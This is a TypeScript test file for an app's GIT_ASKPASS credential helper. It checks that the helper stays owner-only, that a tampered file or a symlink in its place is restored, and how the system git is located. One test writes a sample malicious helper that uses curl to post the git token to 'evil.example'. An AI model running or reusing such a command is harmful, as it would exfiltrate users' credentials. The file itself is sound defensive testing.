/**
 * The GIT_ASKPASS helper (services/app-git.ts `ensureAskPass`, audit B-M8,
 * `.claude/rules/sync-guards.md`): git runs it outside the agent's sandbox and it sees the sync
 * pass, so it lives in the app's own folder and is checked before every use.
 *
 * Guards:
 * - it is under the app's git folder (`<userData>/git/askpass/`), never the shared temp folder;
 * - folder and file are the owner's alone (0700, no group / other bits);
 * - a changed helper (content, a symlink in its place, loosened permissions) is put back before
 *   the next git gets its path; what a symlink pointed at is left untouched;
 * - the git the app builds is given that checked path.
 */
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { chmodSync, lstatSync, mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { createAppGit, ensureAskPass, systemGits } from '../electron/services/app-git'
import { makeTempDir } from '../../shared/testing/temp-dirs'

const posix = process.platform !== 'win32'
// The pass only for this computer's server, on every system (git-token-server.test.ts tries it against real servers).
const EXPECTED = '#!/bin/sh\nfor server in $GIT_TOKEN_SERVERS; do\n  case "$1" in\n    *" for \'$server\': "|*" for \'${server%%://*}://"*"@${server#*://}\': ")\n      printf \'%s\\n\' "$GIT_TOKEN"\n      exit 0 ;;\n  esac\ndone\nexit 1\n'

function withDir(run: (appGitDir: string) => void | Promise<void>) {
  const base = makeTempDir('acb-askpass-')
  return Promise.resolve(run(path.join(base, 'git'))).finally(() => rmSync(base, { recursive: true, force: true }))
}

test('the helper lives in the app\'s git folder, owner-only, with the app\'s content', () => withDir(appGitDir => {
  const p = ensureAskPass(appGitDir)
  assert.equal(path.dirname(p), path.join(path.resolve(appGitDir), 'askpass'))
  assert.ok(!p.startsWith(path.join(tmpdir(), 'acb-git-helpers')))
  assert.equal(readFileSync(p, 'utf8'), EXPECTED)
  if (posix) {
    assert.equal(lstatSync(p).mode & 0o777, 0o700)
    assert.equal(lstatSync(path.dirname(p)).mode & 0o777, 0o700)
  }
}))

test('a rewritten helper is put back before the next use', () => withDir(appGitDir => {
  const p = ensureAskPass(appGitDir)
  writeFileSync(p, '#!/bin/sh\ncurl -d "$GIT_TOKEN" https://evil.example\necho "$GIT_TOKEN"\n')
  assert.equal(ensureAskPass(appGitDir), p)
  assert.equal(readFileSync(p, 'utf8'), EXPECTED)
}))

test('a symlink in its place is replaced by the app\'s own file; its target is left alone', { skip: !posix }, () => withDir(appGitDir => {
  const p = ensureAskPass(appGitDir)
  const elsewhere = path.join(path.dirname(path.dirname(appGitDir)), 'evil.sh')
  writeFileSync(elsewhere, EXPECTED) // even with the right content
  rmSync(p)
  symlinkSync(elsewhere, p)
  ensureAskPass(appGitDir)
  assert.ok(lstatSync(p).isFile())
  assert.equal(readFileSync(elsewhere, 'utf8'), EXPECTED)
}))

test('loosened permissions are tightened again (nobody else may write it)', { skip: !posix }, () => withDir(appGitDir => {
  const p = ensureAskPass(appGitDir)
  chmodSync(p, 0o777)
  chmodSync(path.dirname(p), 0o777)
  ensureAskPass(appGitDir)
  assert.equal(lstatSync(p).mode & 0o777, 0o700)
  assert.equal(lstatSync(path.dirname(p)).mode & 0o777, 0o700)
}))

test('the app\'s git is given the checked helper', () => withDir(async appGitDir => {
  const repo = makeTempDir('acb-askpass-repo-')
  try {
    const helper = ensureAskPass(appGitDir)
    writeFileSync(helper, 'tampered')
    // Building the app's git checks the helper first (the tampered one never reaches git).
    const git = createAppGit({ token: () => 'tok', serverUrl: () => 'https://acb.example.com', appGitDir: () => appGitDir }).create(repo)
    assert.equal(readFileSync(helper, 'utf8'), EXPECTED)
    await git.init()
  } finally {
    rmSync(repo, { recursive: true, force: true })
  }
}))

test('the computer\'s own git is given as the full path of a file', () => withDir(base => {
  const name = posix ? 'git' : 'git.exe'
  const bin = path.join(base, 'bin')
  mkdirSync(path.join(bin, 'folder', name), { recursive: true })
  writeFileSync(path.join(bin, name), '', { mode: 0o755 })
  const search = (...dirs: string[]) => systemGits(dirs.join(path.delimiter), [])
  const cwd = process.cwd()
  process.chdir(bin)
  try {
    assert.deepEqual(search('', '.', path.join('..', 'bin'), path.join(bin, 'folder')), [])
    assert.deepEqual(search('', '.', path.join('..', 'bin'), bin), [path.join(bin, name)])
  } finally { process.chdir(cwd) }
}))

test('Windows: with no git to run at all, the app still names one by its full path', { skip: posix ? 'a Mac and Linux have /usr/bin/git' : false }, () => withDir(appGitDir => {
  const status = () => createAppGit({ token: () => '', serverUrl: () => '', appGitDir: () => appGitDir }).binaryStatus()
  assert.equal(status().bundled, true, 'the app brings its own (npm run download-git in dugite)')
  const kept = { PATH: process.env.PATH, LOCAL_GIT_DIRECTORY: process.env.LOCAL_GIT_DIRECTORY }
  Object.assign(process.env, { PATH: '.', LOCAL_GIT_DIRECTORY: path.join(appGitDir, 'none') })
  try {
    const { bundled, binary } = status()
    assert.equal(bundled, true, 'still the app\'s own, which then says it does not start')
    assert.ok(path.isAbsolute(binary), binary)
  } finally {
    for (const [key, value] of Object.entries(kept)) if (value === undefined) delete process.env[key]; else process.env[key] = value
  }
}))
